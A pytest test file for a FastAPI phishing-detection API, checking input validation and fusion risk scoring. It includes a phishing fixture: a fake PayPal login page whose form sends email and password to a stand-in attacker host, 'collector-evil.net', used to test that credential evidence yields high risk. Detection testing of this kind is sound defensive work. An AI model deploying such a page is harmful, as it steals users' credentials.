from app.main import app
from fastapi.testclient import TestClient

client = TestClient(app)

PHISH_HTML = """<html><head><title>PayPal - Log in</title></head><body><h1>PayPal</h1>
<p>Sign in to your account</p>
<form action="http://collector-evil.net/post.php" method="post">
<input type="text" name="email"><input type="password" name="password">
<button>Log in</button></form></body></html>"""


def no_models(monkeypatch, tmp_path):
    monkeypatch.setenv("PHISHGUARD_URL_MODEL_DIR", str(tmp_path))
    monkeypatch.setenv("PHISHGUARD_EMAIL_MODEL_DIR", str(tmp_path))


def test_no_input_rejected():
    assert client.post("/api/v1/analyze/multimodal", data={}).status_code == 422


def test_invalid_url_rejected():
    assert client.post("/api/v1/analyze/multimodal", data={"url": "ftp://x.com"}).status_code == 422


def test_oversized_field_rejected():
    r = client.post("/api/v1/analyze/multimodal", data={"html": "a" * 500_001})
    assert r.status_code == 422


def test_non_image_upload_rejected():
    r = client.post("/api/v1/analyze/multimodal",
                    files={"screenshot": ("x.png", b"not an image", "image/png")})
    assert r.status_code == 422


def test_models_missing_gives_insufficient_evidence_not_safe(monkeypatch, tmp_path):
    no_models(monkeypatch, tmp_path)
    r = client.post("/api/v1/analyze/multimodal",
                    data={"url": "http://example.com", "email_subject": "Hi", "email_body": "Hello there"})
    assert r.status_code == 200
    body = r.json()
    assert body["fusion"]["risk_category"] == "insufficient_evidence"
    assert body["fusion"]["risk_score"] is None
    assert body["fusion"]["calibrated_probability"] is None


def test_credential_evidence_alone_gives_high_with_missing_listed(monkeypatch, tmp_path):
    no_models(monkeypatch, tmp_path)
    r = client.post("/api/v1/analyze/multimodal",
                    data={"url": "http://paypa1-secure.xyz/login", "html": PHISH_HTML})
    assert r.status_code == 200
    body = r.json()
    assert body["fusion"]["risk_category"] == "high"
    assert "email" in body["fusion"]["missing_modalities"]
    assert len(body["modalities"]) == 4
    assert body["recommended_action"]
    assert body["analysis_id"] and body["created_at"]
    assert "fusion" in body["model_versions"]